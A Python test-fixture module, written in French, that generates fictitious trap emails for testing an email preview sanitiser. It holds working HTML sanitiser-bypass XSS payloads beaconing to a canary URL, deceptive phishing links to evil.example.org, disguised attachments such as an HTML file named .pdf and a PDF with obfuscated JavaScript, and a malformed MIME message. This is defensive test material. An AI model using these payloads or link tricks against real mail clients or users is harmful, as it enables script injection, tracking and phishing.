"""Pièges supplémentaires pour l'aperçu (mails fictifs, domaines example.* uniquement).

Contournements classiques des assainisseurs HTML (mXSS, contenu étranger svg/math, entités dans
les liens, styles qui débordent), adresses que l'œil et le navigateur lisent différemment, et
pièces jointes déguisées.
"""
from mails import PNG_1PX, _base, _zip


def html_contournements(canary, to="alice@example.org"):
    m = _base("Support <support@helpdesk.example.net>", "Vérification de votre compte", to)
    m.set_content("Version texte.\n")
    m.add_alternative(f"""<html><body>
<p>Début</p>
<noscript><p title="</noscript><img src=x onerror=fetch('{canary}/mxss-noscript')>"></p></noscript>
<math><mtext><table><mglyph><style><img src=x onerror=fetch('{canary}/mxss-math')></style></mglyph></table></mtext></math>
<svg/onload=fetch('{canary}/svg-onload')></svg><p>après svg</p>
<scr<script>ipt>fetch('{canary}/split')</script>
<!--[if mso]><v:rect fill="true" src="{canary}/vml.png"></v:rect><![endif]-->
<a href="jav&#x09;ascript:fetch('{canary}/entity-tab')">entité tabulation</a>
<a href="&#106;avascript:fetch('{canary}/entity-j')">entité j</a>
<a href=" data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">data</a>
<a href="vbscript:msgbox(1)">vbscript</a>
<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">
<img src="data:image/png;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">
<img src="//cdn.example.net/promo.png" alt="promo">
<img src="{canary}/pixel2.gif" style="width:1px" height="1px">
<p style="color:red;font-family:'x;position:fixed;top:0'">quote</p>
<p style="background:u\\rl({canary}/escaped.png);color:blue">échappement CSS</p>
<p style="behavior:url(x.htc);-moz-binding:url(x.xml)">comportements</p>
<p STYLE="COLOR:GREEN" Title="majuscules" onMouseOver="fetch('{canary}/case')">casse</p>
<button formaction="{canary}/formaction">Envoyer</button>
<input type="image" src="{canary}/input.png">
<object data="{canary}/o"><param name="movie" value="{canary}/p"></object>
<textarea></textarea><img src=x onerror=fetch('{canary}/after-textarea')>
<title><img src=x onerror=fetch('{canary}/in-title')></title>
<p>Fin</p>
<style>
""", subtype="html")
    return m.as_bytes()


def liens_ambigus(canary, to="alice@example.org"):
    m = _base("Banque Exemple <info@banque.example.com>", "Votre relevé est disponible", to)
    m.set_content("Version texte.\n")
    m.add_alternative("""<p>
<a href="https://evil.example.org\\@banque.example.com/releve">https://banque.example.com/releve</a>
<a href="https://%65vil.example.org/releve">banque.example.com</a>
<a href="http://0xCB.0.113.7/login">banque.example.com</a>
<a href="https://xn--bnque-fta.example.com/">banque.example.com</a>
<a href="https://banque.example.com:8443/">Espace client</a>
<a href="mailto:recuperation@freemail.example.com?subject=x">écrire</a>
<a href="tel:+33-1-00-00-00-00">appeler</a>
<a href="https://banque.example.com/ok">https://banque.example.com/ok</a>
<a href="//evil.example.org/relatif">relatif</a>
</p>""", subtype="html")
    return m.as_bytes()


def pieces_deguisees(canary, to="alice@example.org"):
    m = _base("Comptabilité <compta@fournisseur.example.net>", "Documents de fin d'année", to)
    m.set_content("Bonjour,\nles documents sont joints.\n")
    m.add_attachment(f"<html><body><form action='{canary}/f'></form></body></html>".encode(),
                     maintype="text", subtype="html", filename="facture.pdf")
    m.add_attachment(b"%PDF-1.7\n1 0 obj << /OpenAction << /S /J#61vaScript /J#53 (x) >> >>",
                     maintype="application", subtype="pdf", filename="avis.pdf")
    m.add_attachment(b"MZ\x90\x00" + b"\x00" * 60, maintype="text", subtype="plain",
                     filename="lisez-moi.txt")
    m.add_attachment(_zip({"dossier/archive.zip": _zip({"x.exe": b"MZ"}), "notes.txt": b"ok"}),
                     maintype="application", subtype="zip", filename="dossier.zip")
    m.add_attachment(b"\x00" * 32, maintype="application", subtype="octet-stream",
                     filename="carnet.one")
    m.add_attachment(b"PK\x03\x04tronque", maintype="application", subtype="zip", filename="abime.zip")
    m.add_attachment(PNG_1PX, maintype="image", subtype="png", filename="logo.png")
    return m.as_bytes()


def malforme():
    """Structure cassée : frontière jamais fermée, en-têtes répétés, encodages faux."""
    return (b"From: =?utf-8?b?////?= <a@example.org>\r\nFrom: second <b@example.net>\r\n"
            b"Subject: =?unknown-8bit?q?caf=E9?=\r\nMessage-ID: <malforme@test.example>\r\n"
            b"Content-Type: multipart/mixed; boundary=\"x\"\r\n\r\n"
            b"--x\r\nContent-Type: text/html; charset=nimportequoi\r\nContent-Transfer-Encoding: base64\r\n\r\n"
            b"PHA+Y2Fm6TwvcD4=*@!\r\n"
            b"--x\r\nContent-Type: image/png\r\nContent-ID: <cid@x>\r\nContent-Transfer-Encoding: base64\r\n\r\n"
            b"%%%%\r\n"
            b"--x\r\nContent-Type: application/zip; name=\"\xe9t\xe9.zip\"\r\n\r\nPK\x05\x06" + b"\xff" * 18)


def all_pieges(canary, to="alice@example.org"):
    return {
        "html-contournements": html_contournements(canary, to),
        "liens-ambigus": liens_ambigus(canary, to),
        "pieces-deguisees": pieces_deguisees(canary, to),
        "malforme": malforme(),
    }

